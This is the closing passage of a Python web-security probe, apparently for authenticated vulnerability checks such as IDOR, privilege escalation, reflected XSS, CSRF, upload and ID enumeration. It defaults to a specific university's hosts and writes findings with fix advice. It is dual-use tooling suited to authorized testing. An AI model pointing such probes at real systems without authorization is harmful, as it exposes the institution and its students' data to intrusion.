            tasks += [("P1-P5", "门户 API 专项", self.check_portal_api)]
        if self.records["login"].get("ok"):
            tasks += [("A6", "退出失效", self.check_logout),
                      ("A9", "水平越权", self.check_idor),
                      ("A10", "垂直越权", self.check_vertical),
                      ("A11", "反射型 XSS", self.check_xss),
                      ("A12", "上传接口", self.check_upload),
                      ("A13", "表单 CSRF", self.check_forms_token),
                      ("A14", "缓存头", self.check_cache_headers),
                      ("A15", "编号枚举", self.check_id_enum),
                      ("A16", "字段超量", self.check_pii)]
        total = len(tasks)
        for idx, (code, name, fn) in enumerate(tasks, 1):
            if self.ui is not None:
                self.ui.stage(idx, total, code, name, "")
            t0 = time.time()
            before = len(self.findings)
            try:
                fn()
            except Exception as exc:
                self.log.log("  %s 异常: %s" % (name, exc))
            if self.ui is not None:
                self.ui.stage_done(len(self.findings) - before, "%.1fs" % (time.time() - t0))
        return self.findings

    def payload(self, stamp):
        return {"script": "40_auth_test", "version": VERSION, "stamp": stamp,
                "generated_at": time.strftime("%Y-%m-%d %H:%M:%S"),
                "args": {"target": self.args.target, "port": self.args.port,
                         "mode": "auth", "qps": self.args.qps},
                "stats": self.sess.stats, "findings": self.findings,
                "records": self.records}

    def write_outputs(self, stamp):
        reports = os.path.join(self.args.outdir, "reports")
        os.makedirs(reports, exist_ok=True)
        payload = self.payload(stamp)
        jp = os.path.join(reports, "auth_%s.json" % stamp)
        with open(jp, "w", encoding="utf-8") as fh:
            json.dump(payload, fh, ensure_ascii=False, indent=2)
        mp = os.path.join(reports, "auth_summary_%s.md" % stamp)
        lines = ["# 账号类漏洞探测摘要（%s）" % stamp, "",
                 "- 目标: %s:%d" % (self.args.target, self.args.port),
                 "- 登录: %s" % ("成功" if self.records["login"].get("ok") else "未成功"),
                 "- 请求/失败: %d / %d" % (self.sess.stats["requests"], self.sess.stats["errors"]),
                 "- 发现: %d 条" % len(self.findings), ""]
        for lv in ("critical", "high", "medium", "low", "info"):
            group = [f for f in self.findings if f["level"] == lv]
            if not group:
                continue
            lines.append("## %s（%d 条）" % (LEVEL_CN[lv], len(group)))
            lines.append("")
            for f in group:
                lines += ["### %s" % f["title"], "",
                          "- 目标: `%s`" % f["target"],
                          "- 判定: %s" % f["confidence"],
                          "- 证据: %s" % f["evidence"],
                          "- 复核: %s" % f["verify"],
                          "- 修复: %s" % f["fix"],
                          "- 模块: %s" % f["module"], ""]
        with open(mp, "w", encoding="utf-8-sig", newline="\n") as fh:
            fh.write("\n".join(lines))
        return jp, mp


def parse_args(argv):
    p = argparse.ArgumentParser(description="账号类漏洞探测（只读）")
    p.add_argument("--target", default="www.fjou.cn")
    p.add_argument("--port", type=int, default=443)
    p.add_argument("--login", default="/hytg_login.jsp")
    p.add_argument("--protected", default="/", help="受保护页面路径，用于越权与未认证比对")
    p.add_argument("--vault-item", default=None)
    p.add_argument("--vault", default=os.path.join(HERE, "vault.dat"))
    p.add_argument("--user", default=None)
    p.add_argument("--password", default=None)
    p.add_argument("--cookie", default=None)
    p.add_argument("--xss-param", default="q")
    p.add_argument("--student-id", default=None, help="你自己的学号/工号，用于枚举检查")
    p.add_argument("--idor-path", default=None,
                   help="带 {id} 的详情页模板，例如 /jw/score/detail?xh={id}")
    p.add_argument("--role", default="student", choices=["student", "teacher", "generic"],
                   help="账号角色，影响默认路径集合与提示")
    p.add_argument("--xss-path", default=None, help="搜索类页面路径，默认用 --protected")
    p.add_argument("--portal-host", default=None,
                   help="金智一网通办门户域名（如 i.fjou.edu.cn），启用 P 组门户 API 专项")
    p.add_argument("--cas-host", default="authserver.fjou.edu.cn",
                   help="CAS 服务器域名，用于 P5 http 回跳检查")
    p.add_argument("--gemini-app", default=None,
                   help="Gemini 应用名（如 xsxxgz），启用 grid IDOR 探测")
    p.add_argument("--grid-alias", default="EEG_2", help="grid 查询别名（showGrid 里可见）")
    p.add_argument("--max-admin", type=int, default=6)
    p.add_argument("--qps", type=float, default=1.0)
    p.add_argument("--timeout", type=float, default=12.0)
    p.add_argument("--proxy", default=None)
    p.add_argument("--force-ip", default=None)
    p.add_argument("--outdir", default=HERE)
    p.add_argument("--no-color", action="store_true")
    p.add_argument("--allow-anon", action="store_true")
    p.add_argument("--dry-run", action="store_true")
    return p.parse_args(argv)


def main(argv=None):
    args = parse_args(argv if argv is not None else sys.argv[1:])
    stamp = time.strftime("%Y%m%d_%H%M%S")
    os.makedirs(os.path.join(args.outdir, "logs"), exist_ok=True)
    log = Logger(os.path.join(args.outdir, "logs", "auth_%s.log" % stamp), echo=False)
    at = AuthTest(args, log)
    if args.dry_run:
        if at.ui is not None:
            at.ui.header("账号类漏洞探测 v%s（演练）" % VERSION, "只读", "不会发出任何请求")
            for i, t in enumerate(["Cookie 属性", "登录页与表单", "用户名枚举", "未认证重放",
                                   "退出失效", "水平越权", "垂直越权", "反射型 XSS",
                                   "上传接口", "表单 CSRF", "缓存头"], 1):
                at.ui.w("  %d. %s" % (i, t))
        log.close()
        return 0
    t0 = time.time()
    at.run()
    jp, mp = at.write_outputs(stamp)
    counts = {}
    for f in at.findings:
        counts[f["level"]] = counts.get(f["level"], 0) + 1
    if at.ui is not None:
        rows = [(LEVEL_CN[lv], counts.get(lv, 0), lv) for lv in
                ("critical", "high", "medium", "low", "info")]
        at.ui.summary(rows, "账号类漏洞汇总")
        at.ui.done(time.time() - t0, "请求 %d · 失败 %d"
                   % (at.sess.stats["requests"], at.sess.stats["errors"]))
    print("")
    print("报告已生成：")
    print("  %s" % jp)
    print("  %s" % mp)
    print("下一步：python 20_analyze.py 生成可视化报告")
    log.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())